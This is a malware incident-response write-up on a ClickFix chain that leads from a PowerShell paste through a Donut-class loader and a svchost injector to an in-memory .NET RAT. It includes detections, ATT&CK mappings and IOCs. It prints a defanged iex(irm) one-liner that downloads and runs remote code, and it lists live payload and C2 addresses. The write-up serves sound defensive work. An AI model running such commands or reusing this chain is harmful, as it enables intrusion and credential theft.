---
id: clickfix-clr-rat
title: "ClickFix to CLR RAT Delivery Chain"
summary: "A ClickFix PowerShell paste leads to shellcode, a native injector, and an in-memory .NET implant hiding in a Bluetooth svchost."
category: DFIR
date: 2026-10-02
tags: [clickfix, process-injection, rat, delivery-chain, windows, donut, clr]
---

# ClickFix to CLR RAT Delivery Chain

*Sanitized: no client-identifying details. IOCs shared for defensive use.*

## TL;DR

- A Win+R ClickFix paste runs a PowerShell shellcode runner that pulls a Donut-class loader (`s_enterprise`) and unpacks a native MinGW injector (`mod_s_enterprise`).
- The injector downloads `student_s.bin` and creates a remote thread inside the Bluetooth service's `svchost.exe`, loading an in-memory .NET assembly (`sub00`).
- Post-exploitation telemetry recorded screenshots, Edge DPAPI credential access, and additional unbacked CLR loads with no disk writes.
- Sandbox detonation of `student_s.bin` contacted `91.92.243[.]161:3038` with ~28 MB outbound.

```
CLASS   : ClickFix loader -> in-memory CLR RAT
VECTOR  : Win+R paste -> PowerShell iex(irm)
IMPLANT : Donut-class loader -> native injector -> CLR assembly (sub00)
C2      : 91.92.243[.]161:3038 (sandbox-observed)
IMPACT  : Screenshots, Edge DPAPI credential access, in-memory .NET execution
```

## Attack Chain

<!-- chain -->

```
Win+R paste: PowerShell one-liner around iex(irm hxxp://158.94.211[.]77/?sid=<random>)
  → shellcode runner pulls /s_enterprise from 158.94.211[.]76
  → Donut-style loader → mod_s_enterprise (native injector)
  → fetches enterprise/student_s.bin
  → injects into svchost -k BthAppGroup (BluetoothUserService)
  → CLR assembly sub00 → C2
```

## Analysis

### 1. ClickFix paste and raw x64 loader

The lure had the user press Win+R and paste a PowerShell one-liner built around `iex(irm hxxp://158.94.211[.]77/?sid=<random>)`. The response is a stock shellcode runner that downloads `s_enterprise` from `158.94.211[.]76`, allocates executable memory, and jumps into it.

`s_enterprise` has no PE header and returned nothing useful from `file` or FLOSS. Disassembling the raw x64 in Ghidra showed a PEB walk via `GS:[0x30]`, hashed export resolution, and a context structure that copies an unpacked payload into a buffer before wiping both buffers—Donut-class loader behavior, though without a recovered config to name the exact builder.

### 2. Native injector into Bluetooth `svchost.exe`

The unpacked payload is `mod_s_enterprise`, a MinGW-built injector. `capa` flagged `VirtualAllocEx`, `WriteProcessMemory`, `CreateRemoteThread`, `OpenProcess`, `AdjustTokenPrivileges`, and `WinHttp*`, while UTF-16LE strings named `svchost.exe`, the payload host, and `enterprise/student_s.bin`.

`student_s.bin` is a native PE32+ x64 binary (`ilspycmd` found no managed metadata) whose only notable string is `sub00` alone in `.data`. Defender telemetry captured the injection and follow-on activity:

```
1. Unbacked CLR module load (jq5ksud0)
2. CreateRemoteThreadApiCall -> svchost.exe -k BthAppGroup -p -s BluetoothUserService
3. In-memory CLR assembly load: sub00
4. ScreenshotTaken + Edge DPAPI credential access + additional unbacked CLR loads
```

Nothing observed afterward was Bluetooth-specific—`BluetoothUserService` appears to be an opportunistic hiding spot.

### 3. Sandbox C2 behavior

Detonating `student_s.bin` in a sandbox produced traffic to `91.92.243[.]161:3038` tagged RAT/C2 with roughly 28 MB outbound. Because that IP and volume come from the sandbox rather than victim telemetry, hunt `DeviceNetworkEvents` for matching connections to confirm host-level impact.

## Open Questions

- **Loader builder & CLR hosting:** No Donut config was recovered from `s_enterprise`, and the exact mechanism `student_s.bin` uses to host the CLR wasn't confirmed from its captured imports.
- **Victim-host exfiltration:** The 28 MB outbound transfer to `91.92.243[.]161:3038` was observed only in the sandbox; transferred content and victim-host C2 activity remain unverified.

## Detection

- **Bare-IP PowerShell ClickFix paste:** PowerShell command lines combining `iex` and `irm` against a bare-IP URL (also check the `RunMRU` registry key for Win+R pastes).
- **Remote thread into Bluetooth `svchost`:** `CreateRemoteThreadApiCall` targeting `svchost.exe -k BthAppGroup` from a non-SYSTEM account.
- **Unbacked CLR load in `svchost.exe`:** Any unbacked .NET assembly loading inside `svchost.exe` is rare and high-signal on its own.

## ATT&CK

| ID | Technique | Where |
|----|-----------|-------|
| T1204.004 | User Execution: Malicious Copy and Paste | ClickFix paste |
| T1059.001 | Command and Scripting Interpreter: PowerShell | Stage 1 runner |
| T1620 | Reflective Code Loading | In-memory shellcode, in-memory CLR assemblies |
| T1055 | Process Injection | `mod_s_enterprise` into svchost |
| T1555.003 | Credentials from Password Stores: Credentials from Web Browsers | Edge DPAPI access |
| T1113 | Screen Capture | `ScreenshotTaken` |

## IOCs

### Network

```
158.94.211[.]77                                   ClickFix / Stage 1
158.94.211[.]76                                   Payload host
hxxp://158.94.211[.]76/s_enterprise               Donut shellcode
hxxp://158.94.211[.]76/enterprise/student_s.bin   Secondary PE
91.92.243[.]161:3038                              C2
```

### Hashes

```
mod_s_enterprise  4d9c5a3c56f5747ed6ae519c11e99bb56edfccb324ddf63f7ce8a7ada340485a
                  SHA1 c4b150ad42a10b514a643357c8d7f9a9105f3ba1
                  MD5  881d500742127a52ae5a52a29de66ffb
student_s.bin     53d83e993c624528043881ff9758ef606d77487e682230714c510b272d68b7db
```

### Host

```
CLR assemblies (in memory): jq5ksud0, sub00
Injection target: svchost.exe -k BthAppGroup -p -s BluetoothUserService
student_s.bin compiled: 2026-07-08 23:09:10 UTC
```
